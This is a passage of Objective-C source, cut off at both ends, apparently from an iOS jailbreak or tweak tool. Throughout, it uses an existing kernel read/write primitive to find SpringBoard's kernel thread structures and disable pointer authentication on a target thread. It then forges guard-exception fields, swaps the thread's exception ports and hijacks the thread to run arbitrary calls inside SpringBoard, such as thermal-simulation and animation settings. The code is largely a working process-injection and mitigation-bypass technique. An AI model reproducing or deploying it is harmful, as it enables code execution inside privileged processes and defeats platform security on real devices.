                @"thermal-responds-common")) return NO;
        if (responds & 0xff) {
            uint64_t messageArgs[2] = { productClass, selectorCommon };
            if (!RCDuoRemoteDispatch(
                    signer, targetThread, targetOriginalOptions, exceptionPort,
                    pending, pendingActive, objcMsgSend, messageArgs, 2,
                    NULL, 0, &product, logger, error,
                    @"thermal-common")) return NO;
        }
    }
    if (!product) {
        uint64_t defaultArgs[3] = {
            productClass, selectorResponds, selectorDefault };
        if (!RCDuoRemoteDispatch(
                signer, targetThread, targetOriginalOptions, exceptionPort,
                pending, pendingActive, objcMsgSend, defaultArgs, 3, NULL, 0,
                &responds, logger, error,
                @"thermal-responds-default")) return NO;
        if (responds & 0xff) {
            uint64_t messageArgs[2] = { productClass, selectorDefault };
            if (!RCDuoRemoteDispatch(
                    signer, targetThread, targetOriginalOptions, exceptionPort,
                    pending, pendingActive, objcMsgSend, messageArgs, 2,
                    NULL, 0, &product, logger, error,
                    @"thermal-default")) return NO;
        }
    }
    }
    if (!product) {
        RCLog(logger, @"RC DUO THERMAL FAIL class=0x%016llx instance=0",
              productClass);
        if (error && !*error) *error = RCError(252,
            @"CommonProduct had no shared instance");
        return NO;
    }

    uint64_t nominalString = 0;
    uint64_t stringArgs[3] = {
        selectorNSString, selectorString, buffer + kThermalNominalOffset };
    if (!RCDuoRemoteDispatch(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcMsgSend, stringArgs, 3, NULL, 0,
            &nominalString, logger, error, @"thermal-nominal") ||
        !nominalString) {
        RCLog(logger, @"RC DUO THERMAL FAIL class=0x%016llx instance=0x%016llx string=0",
              productClass, product);
        if (error && !*error) *error = RCError(253,
            @"could not create the nominal thermal string");
        return NO;
    }

    uint64_t respondsPut = 0;
    uint64_t putRespondsArgs[3] = {
        product, selectorResponds, selectorPut };
    if (!RCDuoRemoteDispatch(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcMsgSend, putRespondsArgs, 3, NULL, 0,
            &respondsPut, logger, error, @"thermal-responds-put") ||
        !(respondsPut & 0xff)) {
        RCLog(logger, @"RC DUO THERMAL FAIL class=0x%016llx instance=0x%016llx put_responds=%llu",
              productClass, product, respondsPut);
        if (error && !*error) *error = RCError(254,
            @"CommonProduct did not respond to putDeviceInThermalSimulationMode:");
        return NO;
    }

    uint64_t putResult = 0;
    uint64_t putArgs[3] = { product, selectorPut, nominalString };
    if (!RCDuoRemoteDispatch(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcMsgSend, putArgs, 3, NULL, 0,
            &putResult, logger, error, @"thermal-put")) {
        return NO;
    }

    uint64_t simulation = UINT64_MAX;
    uint64_t simResponds = 0;
    uint64_t simRespondsArgs[3] = {
        product, selectorResponds, selectorSimulation };
    if (RCDuoRemoteDispatch(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcMsgSend, simRespondsArgs, 3, NULL, 0,
            &simResponds, logger, NULL, @"thermal-responds-simulation") &&
        (simResponds & 0xff)) {
        uint64_t simArgs[2] = { product, selectorSimulation };
        uint64_t simValue = 0;
        if (RCDuoRemoteDispatch(
                signer, targetThread, targetOriginalOptions, exceptionPort,
                pending, pendingActive, objcMsgSend, simArgs, 2, NULL, 0,
                &simValue, logger, NULL, @"thermal-simulation")) {
            simulation = simValue;
        }
    }
    RCLog(logger,
        @"RC DUO THERMAL PASS class=0x%016llx instance=0x%016llx put=0x%016llx simulation=%llu",
        productClass, product, putResult, simulation);
    if (progress) progress(3);
    return YES;
}

static BOOL RCDuoEnableNoPtrauthThreadState(
    uint64_t targetThread, uint64_t originalMachineFlagsWord,
    krw_log_block_t logger, NSError **error) {
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    uint64_t desired = originalMachineFlagsWord |
        (uint64_t)RCArmMachineThreadDisableUserJOP;
    BOOL alreadyEnabled = desired == originalMachineFlagsWord;
    if (!alreadyEnabled &&
        !RCWrite64(targetThread + o->thread_machine_flags, desired, error,
                   @"target ARM_MACHINE_THREAD_DISABLE_USER_JOP")) {
        return NO;
    }
    uint64_t readback = 0;
    if (!RCRead64(targetThread + o->thread_machine_flags, &readback, error,
                  @"target machine flags readback") ||
        readback != desired) {
        if (error && !*error) *error = RCError(168,
            [NSString stringWithFormat:
                @"target no-ptrauth flag readback mismatch: got=0x%016llx expected=0x%016llx",
                readback, desired]);
        return NO;
    }
    RCLog(logger,
        @"RC DUO STATE_MODE no_ptrauth=1 already=%d machine_word=0x%016llx persistent=target-lifetime",
        alreadyEnabled, readback);
    return YES;
}

static BOOL RCRunDuoRemoteCall(const RCDuoAnimSpeedOptions *animOptions,
                               const RCDuoWallpaperZoomOptions *wallpaperZoomOptions,
                               const RCDuoGlassCleanupOptions *glassOptions,
                               const RCDuoThermalOptions *thermalOptions,
                               const char *requestedTargetName,
                               void (^progress)(NSInteger),
                               krw_log_block_t logger, NSError **error) {
    NSUInteger actionCount = (animOptions ? 1 : 0) +
        (wallpaperZoomOptions ? 1 : 0) + (glassOptions ? 1 : 0) +
        (thermalOptions ? 1 : 0);
    if (actionCount != 1) {
        if (error) *error = RCError(202,
            @"Duo RemoteCall requires exactly one action");
        return NO;
    }
    NSString *actionName = animOptions ? @"animation-settings" :
        (wallpaperZoomOptions ? @"wallpaper-zoom" :
         (glassOptions ? @"glass-cleanup" : @"thermal-control"));
    if (!krw_duo_remotecall_milestone_is_supported()) {
        if (error) *error = RCError(1,
            @"RemoteCall milestone requires an exact supported x1 build");
        return NO;
    }
    // An arm64 slice can execute PACIA as a no-op on this device. Reject it
    // before touching the target, even if a future carrier clears the gate.
    if (!krw_duo_pac_self_test(NULL, error)) return NO;
    if (!krw_is_ready()) {
        if (error) *error = RCError(2, @"KRW is not initialized");
        return NO;
    }
    KRWInfo info = krw_info();
    // Run 49 proved the complete queued handoff with a foreground worker on
    // owned threads. The capability bit describes the controller's local
    // carrier and remains unset. Require the authenticated live worker here
    // so every read, write, and quiesce in this call uses that carrier.
    if (!gRCDuoWorkerIO || gRCDuoWorkerIO->fd < 0 ||
        gRCDuoWorkerIO->pendingScriptSequence ||
        gRCDuoWorkerIO->slide != info.kernelSlide ||
        gRCDuoWorkerIO->base != info.kernelBase) {
        if (error) *error = RCError(68,
            @"Duo RemoteCall requires an authenticated worker I/O session on this boot");
        return NO;
    }
    if (!(info.capabilities & KRWCapabilityArbitraryMappedRead) ||
        !(info.capabilities & KRWCapabilityArbitraryMappedWrite)) {
        if (error) *error = RCError(3, @"mapped kernel read/write unavailable");
        return NO;
    }

    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    NSError *operationError = nil;
    mach_port_t selfThreadMach = MACH_PORT_NULL;
    mach_port_t dummyThreadMach = MACH_PORT_NULL;
    mach_port_t exceptionPort = MACH_PORT_NULL;
    uint64_t selfProc = 0, selfTask = 0, selfThread = 0;
    uint64_t targetProc = 0, targetTask = 0, targetThread = 0, targetTro = 0;
    uint64_t targetListHead = 0;
    uint32_t targetCtid = 0;
    NSArray<NSString *> *processArguments =
        NSProcessInfo.processInfo.arguments;
    unsigned requestedThreadIndex = 0;
    BOOL logTargetThreads =
        [processArguments containsObject:@"--rc-log-threads"];
    NSUInteger threadArgIndex =
        [processArguments indexOfObject:@"--rc-thread-index"];
    if (threadArgIndex != NSNotFound &&
        threadArgIndex + 1 < processArguments.count) {
        NSInteger value =
            processArguments[threadArgIndex + 1].integerValue;
        if (value >= 0 && value < 512) requestedThreadIndex = (unsigned)value;
    }
    uint64_t threadCursor = 0;
    uint32_t selfSharedCacheSlide = 0, targetSharedCacheSlide = 0;
    uint64_t dummyThread = 0, dummyTro = 0;
    uint64_t targetRopKey = 0, targetJopKey = 0;
    uint64_t targetOriginalOptions = 0;
    uint64_t targetOriginalMachineFlagsWord = 0;
    uint64_t originalActionsPointer = 0;
    uint64_t originalGuardWord = 0;
    uint64_t originalMachInfo = 0, originalCode = 0, originalASTWord = 0;
    uint64_t guardWordAddress = 0, deliverGuardWord = 0;
    uint64_t machInfoAddress = 0, codeAddress = 0, astWordAddress = 0;
    uint64_t guardCode = 0, machInfo = RCOSReasonGuard;
    uint64_t astBit = 0, astWord = 0;
    BOOL actionsMayBeInstalled = NO;
    BOOL dummyMutexSafe = YES;
    BOOL guardPatched = NO, guardFieldsPatched = NO;
    BOOL injectionPatched = NO;
    BOOL readSessionOpen = NO, postWakeRestored = NO;
    BOOL firstExceptionReceived = NO, firstExceptionReplied = NO;
    BOOL returnExceptionReceived = NO, returnExceptionReplied = NO;
    BOOL targetParked = NO;
    BOOL postTargetQuiesced = NO;
    BOOL handlerCleared = NO;
    BOOL targetNoPtrauthEnabled = NO;
    RCDuoPACSigner pacSigner;
    RCInitializePACSigner(&pacSigner);
    RCDuoExceptionMessage firstException = {0};
    RCDuoExceptionMessage returnException = {0};
    BOOL success = NO;

    RCLog(logger, @"RC DUO BEGIN target=%s slide=0x%016llx",
          requestedTargetName, info.kernelSlide);
    gRCProcFindLogger = logger;
    if (progress) progress(0);
    pid_t springBoardPID = RCTargetPIDFromArguments();
    if (!RCReadSessionBegin(&operationError,
                            @"remote-call discovery")) goto cleanup;
    readSessionOpen = YES;
    if (!RCResolveProcByPID(getpid(), info.kernelSlide, &selfProc,
                            &operationError)) goto cleanup;
    if (springBoardPID > 1) {
        if (!RCResolveProcByPID(springBoardPID, info.kernelSlide,
                                &targetProc, &operationError)) goto cleanup;
    } else if (!RCResolveProcByName(requestedTargetName, info.kernelSlide,
                                    &targetProc, &springBoardPID,
                                    &operationError)) {
        goto cleanup;
    }
    selfTask = selfProc + o->proc_task;
    targetTask = targetProc + o->proc_task;
    if (!RCRead32(selfTask + o->task_shared_region_slide,
                  &selfSharedCacheSlide, &operationError,
                  @"remote-call self shared-cache slide") ||
        !RCRead32(targetTask + o->task_shared_region_slide,
                  &targetSharedCacheSlide, &operationError,
                  @"remote-call target shared-cache slide")) {
        goto cleanup;
    }
    selfThreadMach = mach_thread_self();
    if (!MACH_PORT_VALID(selfThreadMach) ||
        !RCResolvePortKobject(selfTask, selfThreadMach, &selfThread,
                              &operationError)) goto cleanup;

    if (RCTargetPIDFromArguments() <= 1) {
        char targetName[17] = {0};
        if (!RCRead(targetProc + o->proc_name, targetName,
                    sizeof(targetName) - 1,
                    &operationError, @"target proc name") ||
            strcmp(targetName, requestedTargetName) != 0) {
            if (!operationError) operationError = RCError(40,
                [NSString stringWithFormat:
                    @"kernel PID hash did not resolve %s",
                    requestedTargetName]);
            goto cleanup;
        }
    }
    targetListHead = targetTask + o->task_threads;
    if (!RCReadPointer(targetListHead, &threadCursor, &operationError,
                       @"target first thread")) {
        goto cleanup;
    }
    for (unsigned index = 0;
         threadCursor && index < 512; ++index) {
        uint32_t ctid = 0, ast = 0;
        uint64_t options = 0, machineFlags = 0, cpuData = 0;
        uint64_t savedAddress = 0;
        RCDuoSavedStateHead savedHead = {0};
        RCDuoSavedStateTail savedTail = {0};
        BOOL savedOK = RCReadSavedStateSparse(
            threadCursor, &savedAddress, &savedHead, &savedTail,
            NULL, @"thread list");
        if (RCRead32(threadCursor + o->thread_ctid, &ctid,
                     &operationError, @"thread list ctid") &&
            RCRead64(threadCursor + o->thread_options, &options,
                     &operationError, @"thread list options") &&
            RCRead64(threadCursor + o->thread_machine_flags,
                     &machineFlags, &operationError,
                     @"thread list machine flags") &&
            RCRead64(threadCursor + o->thread_machine_cpu_data,
                     &cpuData, &operationError,
                     @"thread list cpu data") &&
            RCRead32(threadCursor + o->thread_ast, &ast,
                     &operationError, @"thread list ast")) {
            if (logTargetThreads) {
                RCLog(logger,
                    @"RC DUO THREAD idx=%u ptr=0x%016llx ctid=0x%x opts=0x%llx flags=0x%llx cpu=0x%016llx ast=0x%x saved=%d pc=0x%016llx lr=0x%016llx sp=0x%016llx",
                    index, threadCursor, ctid,
                    (unsigned long long)options,
                    (unsigned long long)machineFlags, cpuData, ast,
                    savedOK ? 1 : 0,
                    savedOK ? (unsigned long long)savedTail.pc : 0,
                    savedOK ? (unsigned long long)savedTail.lr : 0,
                    savedOK ? (unsigned long long)savedTail.sp : 0);
            }
            if (index == requestedThreadIndex) {
                targetThread = threadCursor;
                targetCtid = ctid;
                break;
            }
        } else {
            goto cleanup;
        }
        uint64_t nextThread = 0;
        if (!RCReadPointer(
                threadCursor + o->thread_task_threads, &nextThread,
                &operationError, @"thread list next")) {
            goto cleanup;
        }
        if (!nextThread || nextThread == threadCursor) break;
        threadCursor = nextThread;
    }
    if (!targetThread) {
        operationError = RCError(41, [NSString stringWithFormat:
            @"target thread index %u was absent", requestedThreadIndex]);
        goto cleanup;
    }
    if (!RCReadPointer(targetThread + o->thread_t_tro, &targetTro,
                       &operationError, @"target thread_ro")) {
        goto cleanup;
    }
    RCDiscoverThreadROTaskOffset(targetTro, targetTask);
    uint64_t troOwner = 0, troTask = 0;
    if (!RCReadPointer(targetTro + o->thread_ro_owner, &troOwner,
                       &operationError, @"thread_ro owner") ||
        !RCReadPointer(targetTro + o->thread_ro_task, &troTask,
                       &operationError, @"thread_ro task") ||
        !RCRead64(targetTro + o->thread_ro_exc_actions,
                  &originalActionsPointer, &operationError,
                  @"thread_ro exception actions") ||
        !RCRead64(targetThread + o->thread_rop_pid, &targetRopKey,
                  &operationError, @"target ROP key") ||
        !RCRead64(targetThread + o->thread_jop_pid, &targetJopKey,
                  &operationError, @"target JOP key") ||
        !RCRead64(targetThread + o->thread_options, &targetOriginalOptions,
                  &operationError, @"target original thread options") ||
        !RCRead64(targetThread + o->thread_machine_flags,
                  &targetOriginalMachineFlagsWord, &operationError,
                  @"target original machine flags") ||
        troOwner != targetThread || troTask != targetTask ||
        targetCtid == 0) {
        if (!operationError) operationError = RCError(41,
            @"target thread snapshot did not match");
        goto cleanup;
    }
    if (originalActionsPointer != 0 &&
        !(targetOriginalMachineFlagsWord &
          RCArmMachineThreadDisableUserJOP)) {
        operationError = RCError(59,
            @"target thread had unrecognized pre-existing exception actions");
        goto cleanup;
    }
    if (originalActionsPointer != 0) {
        /* A previous RemoteCall process may have exited after restoring the
         * thread but before its null-port TRO rotation completed. The
         * persistent x1 state-mode bit is the provenance marker that lets the
         * next launch safely replace that stale action through XNU. */
        RCLog(logger,
            @"RC DUO HANDLER stale_action=0x%016llx provenance=no-ptrauth replacing=1",
            originalActionsPointer);
    }
    if ((targetRopKey | targetJopKey) == 0) {
        operationError = RCError(60, @"target PAC keys were both zero");
        goto cleanup;
    }
    if (targetOriginalOptions & RCThreadInMachException) {
        operationError = RCError(109,
            @"target thread was already handling a Mach exception");
        goto cleanup;
    }

    // Snapshot and validate every value needed to arm the guard before the
    // TRO handoff.  After the helper returns, the slow carrier performs only
    // writes to the task/thread objects and never dereferences the captured
    // threads_ro allocation until the target is parked on our exception port.
    guardWordAddress = targetTask + (o->task_exc_guard & ~7U);
    machInfoAddress = targetThread + o->thread_mach_exc_os_reason;
    codeAddress = targetThread + o->thread_mach_exc_code;
    astWordAddress = targetThread + (o->thread_ast & ~7U);
    if (!RCRead64(guardWordAddress, &originalGuardWord, &operationError,
                  @"task_exc_guard qword") ||
        !RCRead64(machInfoAddress, &originalMachInfo, &operationError,
                  @"thread mach_exc info") ||
        !RCRead64(codeAddress, &originalCode, &operationError,
                  @"thread mach_exc code") ||
        !RCRead64(astWordAddress, &originalASTWord, &operationError,
                  @"thread AST qword")) goto cleanup;
    unsigned guardShift = (o->task_exc_guard & 7U) * 8U;
    uint32_t guard = (uint32_t)(originalGuardWord >> guardShift);
    if (guard & 0xffff0000U) {
        operationError = RCError(44, @"task_exc_guard high bits were nonzero");
        goto cleanup;
    }
    uint32_t deliverGuard =
        (guard & ~(TASK_EXC_GUARD_MP_CORPSE | TASK_EXC_GUARD_MP_FATAL)) |
        TASK_EXC_GUARD_MP_DELIVER;
    uint64_t guardMask = UINT64_C(0xffffffff) << guardShift;
    deliverGuardWord = (originalGuardWord & ~guardMask) |
        ((uint64_t)deliverGuard << guardShift);
    guardCode = ((uint64_t)GUARD_TYPE_MACH_PORT << 61) |
        ((uint64_t)kGUARD_EXC_INVALID_RIGHT << 32) | UINT64_C(0xf503);
    unsigned astShift = (o->thread_ast & 7U) * 8U;
    astBit = (uint64_t)RCASTGuard << astShift;
    astWord = originalASTWord | astBit;
    if (originalASTWord & astBit) {
        operationError = RCError(63,
            @"target thread already carried AST_GUARD");
        goto cleanup;
    }
    if (machInfo <= originalMachInfo || guardCode <= originalCode) {
        operationError = RCError(67,
            @"guard exception fields were not monotonic on H18");
        goto cleanup;
    }
    RCLog(logger,
        @"RC DUO TARGET pid=%d proc=0x%016llx task=0x%016llx thread=0x%016llx tro=0x%016llx ctid=0x%x list=head-oldest",
        springBoardPID, targetProc, targetTask, targetThread, targetTro,
        targetCtid);

    exceptionPort = RCCreateExceptionPort(&operationError);
    if (!MACH_PORT_VALID(exceptionPort)) goto cleanup;
    // Resolving each candidate costs several restored ANE reads. One live
    // candidate is enough now that the blocked helper stack uses an exact
    // retarget store rather than H18's unsigned max carrier.
    enum { RCDummyCandidateCount = 1 };
    mach_port_t candidateMach[RCDummyCandidateCount] = {0};
    uint64_t candidateThread[RCDummyCandidateCount] = {0};
    uint64_t candidateTro[RCDummyCandidateCount] = {0};
    kern_return_t kr = KERN_FAILURE;
    int selectedCandidate = -1;
    for (unsigned candidate = 0; candidate < RCDummyCandidateCount;
         ++candidate) {
        NSError *candidateError = nil;
        kr = thread_create(mach_task_self(), &candidateMach[candidate]);
        BOOL resolved = kr == KERN_SUCCESS &&
            RCResolvePortKobject(selfTask, candidateMach[candidate],
                                 &candidateThread[candidate],
                                 &candidateError) &&
            RCReadPointer(candidateThread[candidate] + o->thread_t_tro,
                          &candidateTro[candidate],
                          &candidateError, @"dummy thread_ro");
        if (resolved) {
            selectedCandidate = (int)candidate;
            break;
        }
        if (!resolved && candidateError) operationError = candidateError;
    }
    if (selectedCandidate >= 0) {
        dummyThreadMach = candidateMach[selectedCandidate];
        dummyThread = candidateThread[selectedCandidate];
        dummyTro = candidateTro[selectedCandidate];
        RCLog(logger,
            @"RC DUO DUMMY candidate=%d/%d tro=0x%016llx target=0x%016llx ordering=exact-no-order",
            selectedCandidate + 1, RCDummyCandidateCount, dummyTro, targetTro);
    }
    for (unsigned candidate = 0; candidate < RCDummyCandidateCount;
         ++candidate) {
        if ((int)candidate == selectedCandidate ||
            !MACH_PORT_VALID(candidateMach[candidate])) continue;
        thread_terminate(candidateMach[candidate]);
        mach_port_deallocate(mach_task_self(), candidateMach[candidate]);
    }
    if (!MACH_PORT_VALID(dummyThreadMach)) {
        if (!operationError) operationError = RCError(42,
            @"dummy thread could not be resolved for the TRO dance");
        goto cleanup;
    }

    void *getpidSymbol = dlsym(RTLD_DEFAULT, "getpid");
    if (!getpidSymbol) {
        operationError = RCError(45, @"dlsym(getpid) failed");
        goto cleanup;
    }
    intptr_t getpidSlide = 0;
    if (!RCDyldSlideForAddress(getpidSymbol, &getpidSlide) ||
        getpidSlide < 0 || (uint64_t)getpidSlide > UINT32_MAX ||
        (uint32_t)getpidSlide != selfSharedCacheSlide) {
        operationError = RCError(45, [NSString stringWithFormat:
            @"local shared-cache slide mismatch: dyld=0x%llx task=0x%x",
            (uint64_t)getpidSlide, selfSharedCacheSlide]);
        goto cleanup;
    }
    if (!RCPreparePACSigner(selfTask, targetRopKey, targetJopKey,
                            &pacSigner, &operationError)) {
        goto cleanup;
    }
    pacSigner.localSharedCacheSlide = selfSharedCacheSlide;
    pacSigner.targetSharedCacheSlide = targetSharedCacheSlide;
    uint64_t targetGetpid = 0;
    if (!RCDuoTranslateSharedCacheAddress(
            &pacSigner, (uint64_t)(uintptr_t)getpidSymbol, YES,
            &targetGetpid, &operationError, @"getpid")) goto cleanup;
    RCLog(logger,
          @"RC DUO PAC prepared thread=0x%016llx cooperative=1 self_slide=0x%08x target_slide=0x%08x target_getpid=0x%016llx",
          pacSigner.kernelThread, selfSharedCacheSlide,
          targetSharedCacheSlide, targetGetpid);
    if ([NSProcessInfo.processInfo.arguments
            containsObject:@"--rc-worker-getpid-preflight"]) {
        uint64_t signedPC = 0, signedLR = 0;
        if (!RCExecutePACSigner(&pacSigner,
                targetGetpid,
                UINT64_C(0x7481000000000000),
                UINT64_C(0x401), UINT64_C(0x77d3000000000000),
                &signedPC, &signedLR, &operationError)) goto cleanup;
        RCLog(logger,
              @"RC DUO TARGET_PREFLIGHT pass=1 signed_pc=0x%016llx signed_lr=0x%016llx springboard_mutated=0",
              signedPC, signedLR);
        success = YES;
        goto cleanup;
    }

    /* ForceQuit's session model disables cross-task pointer authentication
     * before the first exception. On this exact arm64e.x1 kernel, both state
     * conversion directions test thread+0x100 bit 0 and emit/accept a
     * canonical ARM_THREAD_STATE64 with NO_PTRAUTH. That makes the original
     * exception snapshot replayable and avoids forging a kernel-signed PC.
     * Keep the bit for this SpringBoard thread's lifetime so another launch
     * on the same boot can use the same proven state mode. */
    if (!RCDuoEnableNoPtrauthThreadState(
            targetThread, targetOriginalMachineFlagsWord,
            logger, &operationError)) goto cleanup;
    targetNoPtrauthEnabled = YES;

    // Cyanide clears MP_FATAL/MP_CORPSE before it arms any thread, so this is
    // intentionally an exact (potentially decreasing) update. Preserve the
    // neighboring task field and mutate SpringBoard only after the signer,
    // dummy thread, and exception port are all prepared.
    guardPatched = YES;
    if (!RCWrite64(guardWordAddress, deliverGuardWord, &operationError,
                   @"task_exc_guard delivery")) goto cleanup;
    uint64_t guardReadback = 0;
    if (!RCRead64(guardWordAddress, &guardReadback, &operationError,
                  @"task_exc_guard delivery readback") ||
        guardReadback != deliverGuardWord) {
        if (!operationError) operationError = RCError(66,
            [NSString stringWithFormat:
                @"task_exc_guard readback mismatch: got=0x%016llx expected=0x%016llx",
                guardReadback, deliverGuardWord]);
        goto cleanup;
    }
    RCLog(logger,
        @"RC DUO GUARD address=0x%016llx original=0x%016llx deliver=0x%016llx",
        guardWordAddress, originalGuardWord, deliverGuardWord);

    // Prepare and verify every target-thread field before the TRO swap.  Once
    // exception actions are installed the old threads_ro allocation may be
    // retired, so no slow read is allowed between helper completion and AST.
    uint64_t armedMachInfo = 0, armedCode = 0;
    BOOL injectOK = NO;
    for (unsigned attempt = 0; attempt < 3 && !injectOK; ++attempt) {
        if (!RCWriteMonotonicMax64(machInfoAddress, machInfo, &operationError,
                       @"thread mach_exc guard type")) goto cleanup;
        guardFieldsPatched = YES;
        if (!RCWriteMonotonicMax64(codeAddress, guardCode, &operationError,
                       @"thread mach_exc guard code")) goto cleanup;
        if (!RCRead64(machInfoAddress, &armedMachInfo, &operationError,
                      @"thread mach_exc guard type readback") ||
            !RCRead64(codeAddress, &armedCode, &operationError,
                      @"thread mach_exc guard code readback")) {
            goto cleanup;
        }
        injectOK = armedMachInfo == machInfo && armedCode == guardCode;
        if (!injectOK) {
            RCLog(logger,
                  @"RC DUO INJECT retry attempt=%u info=0x%016llx/0x%016llx code=0x%016llx/0x%016llx",
                  attempt, armedMachInfo, machInfo, armedCode, guardCode);
            usleep(20000);
        }
    }
    if (!injectOK) {
        operationError = RCError(64, [NSString stringWithFormat:
            @"thread guard-field readback mismatch: info=0x%016llx/0x%016llx code=0x%016llx/0x%016llx",
            armedMachInfo, machInfo, armedCode, guardCode]);
        goto cleanup;
    }
    RCLog(logger,
        @"RC DUO INJECT fields_ready=1 info=0x%016llx code=0x%016llx",
        armedMachInfo, armedCode);

    if (!RCReadSessionEnd(&operationError,
                          @"remote-call discovery")) goto cleanup;
    readSessionOpen = NO;

    // In particular, drain the model that read targetTro+exc_actions before
    // thread_set_exception_ports can retire that threads_ro allocation.
    if (!RCQuiesceTransport(180000, logger, &operationError, @"pre-tro")) {
        goto cleanup;
    }

    exception_mask_t masks = EXC_MASK_GUARD | EXC_MASK_BAD_ACCESS |
        EXC_MASK_BAD_INSTRUCTION | EXC_MASK_BREAKPOINT | EXC_MASK_ARITHMETIC;
    RCDuoTROPostWakePlan postWake = {
        .triggerAddress = astWordAddress,
        .triggerValue = astWord,
        .restoreAddress = { machInfoAddress, codeAddress },
        .restoreValue = { originalMachInfo, originalCode },
    };
    if (!RCSetExceptionPortWithTRODance(
            selfTask, targetTask, targetThread,
            targetTro,
            targetCtid,
            dummyThreadMach, dummyThread, dummyTro, masks, exceptionPort,
            EXCEPTION_STATE | MACH_EXCEPTION_CODES,
            ARM_THREAD_STATE64, &postWake,
            &actionsMayBeInstalled, &dummyMutexSafe, NULL,
            logger, &operationError)) goto cleanup;
    actionsMayBeInstalled = YES;
    // The worker issues AST_GUARD only after the exception action is live;
    // the validated exception message is the authoritative completion proof.
    injectionPatched = YES;
    RCLog(logger, @"RC DUO INJECT ast=0x%x code=0x%016llx state=issued",
          RCASTGuard, guardCode);

    if (!RCWaitExceptionLogged(exceptionPort, &firstException, 10000,
                               &operationError, @"SpringBoard EXC_GUARD",
                               logger)) {
        goto cleanup;
    }
    firstExceptionReceived = YES;
    if (!RCExceptionIsInjectedGuard(&firstException, guardCode)) {
        operationError = RCError(65, [NSString stringWithFormat:
            @"first trap was not the injected EXC_GUARD: exception=%u code=0x%016llx",
            firstException.exception,
            firstException.codeCount ? firstException.code[0] : 0]);
        goto cleanup;
    }
    if (!RCDuoWorkerIOTRORestore(gRCDuoWorkerIO,
                                  &operationError)) goto cleanup;
    postWakeRestored = YES;
    guardFieldsPatched = NO;
    injectionPatched = NO;
    RCLog(logger,
        @"RC DUO TRAP exception=%u pc=0x%016llx lr=0x%016llx sp=0x%016llx flags=0x%x",
        firstException.exception, firstException.state.pc,
        firstException.state.lr, firstException.state.sp,
        firstException.state.flags);
    if (!targetNoPtrauthEnabled ||
        !(firstException.state.flags & RCArmThreadState64NoPtrauth) ||
        !firstException.state.pc ||
        firstException.state.pc > kDuoUserVAMask ||
        !firstException.state.sp ||
        firstException.state.sp > kDuoUserVAMask) {
        operationError = RCError(168, [NSString stringWithFormat:
            @"target did not deliver canonical NO_PTRAUTH state: pc=0x%016llx sp=0x%016llx flags=0x%x",
            firstException.state.pc, firstException.state.sp,
            firstException.state.flags]);
        goto cleanup;
    }

    /* iPhone16,2 / 24A446 uses the composed exact-write path, whose
     * write64ExactAtAddress sleeps 1200 ms per store (zeroMapCount == 2).
     * The setup phase has to close its bulk read session before the TRO dance,
     * but once the target thread is parked in its first exception the session
     * can be opened again. Every exception reply then clears thread_options
     * through krw_kwrite64_observed instead of paying the exact-write delay
     * on every RemoteCall; otherwise the animation-settings sequence is far
     * longer than SpringBoard's watchdog window. */
    if (KRWDuoRemoteCallCurrentTarget() ==
            KRWDuoRemoteCallTarget24A446H18Phone16) {
        if (!RCReadSessionBegin(&operationError,
                                @"remote-call animation")) goto cleanup;
        readSessionOpen = YES;
        RCLog(logger,
              @"RC DUO BULK_SESSION opened=1 purpose=%@ target=iPhone16,2",
              actionName);
    }

    RCDuoThreadState callState = firstException.state;
    uint64_t signedPC = 0, signedLR = 0;
    BOOL noPtrauthDispatch =
        (callState.flags & RCArmThreadState64NoPtrauth) != 0;
    if (noPtrauthDispatch) {
        signedPC = targetGetpid;
        signedLR = UINT64_C(0x401);
    } else {
        uint64_t pcModifier = RCBlendDiscriminator(
            callState.flags, UINT64_C(0x7481000000000000));
        uint64_t lrModifier = RCBlendDiscriminator(
            callState.flags, UINT64_C(0x77d3000000000000));
        if (!RCExecutePACSigner(
                &pacSigner, targetGetpid, pcModifier,
                UINT64_C(0x401), lrModifier, &signedPC, &signedLR,
                &operationError)) goto cleanup;
    }
    callState.flags &= ~(RCArmThreadState64IBSignedLR |
                         RCArmThreadState64KernelSignedPC |
                         RCArmThreadState64KernelSignedLR);
    callState.pc = signedPC;
    callState.lr = signedLR;
    if (!RCPrepareCrossProcessExceptionReply(
            targetThread, targetOriginalOptions, @"dispatch", logger,
            &operationError)) goto cleanup;
    RCLog(logger,
          @"RC DUO DISPATCH mode=%@ pc=0x%016llx lr=0x%016llx post_trap_krw=options-clear",
          noPtrauthDispatch ? @"no-ptrauth" : @"signed",
          signedPC, signedLR);
    memset(callState.x, 0, 8 * sizeof(callState.x[0]));
    if (!RCReplyException(&firstException, &callState, &operationError,
                          @"SpringBoard getpid")) goto cleanup;
    firstExceptionReplied = YES;

    // Once execution has been dispatched, this port must remain actively
    // serviced until the target parks at the return sentinel.
    if (!RCWaitExceptionLogged(exceptionPort, &returnException,
                               kRCDuoExceptionWaitTimeoutMs,
                               &operationError, @"SpringBoard getpid return",
                               logger)) {
        goto cleanup;
    }
    returnExceptionReceived = YES;
    pid_t observedPID = (pid_t)returnException.state.x[0];
    BOOL validReturnTrap = returnException.exception == EXC_BAD_ACCESS &&
        returnException.codeCount >= 2 && returnException.code[1] == 0x401;
    RCLog(logger,
        @"RC DUO RETURN exception=%u code0=0x%016llx code1=0x%016llx pc=0x%016llx x0=0x%016llx valid=%d",
        returnException.exception,
        returnException.codeCount ? returnException.code[0] : 0,
        returnException.codeCount >= 2 ? returnException.code[1] : 0,
        returnException.state.pc, returnException.state.x[0], validReturnTrap);

    BOOL pendingActive = YES;
    BOOL actionPassed = NO;
    RCDuoThreadState phaseOriginalState = firstException.state;
    if (validReturnTrap && observedPID == springBoardPID) {
        if (animOptions) {
            actionPassed = RCDuoApplyAnimationSpeed(
                &pacSigner, targetThread, targetOriginalOptions,
                exceptionPort, &returnException, &pendingActive,
                animOptions, progress, logger, &operationError);
        } else if (wallpaperZoomOptions) {
            actionPassed = RCDuoApplyWallpaperZoom(
                &pacSigner, targetThread, targetOriginalOptions,
                exceptionPort, &returnException, &pendingActive,
                wallpaperZoomOptions, progress, logger, &operationError);
        } else if (thermalOptions) {
            actionPassed = RCDuoApplyThermalControl(
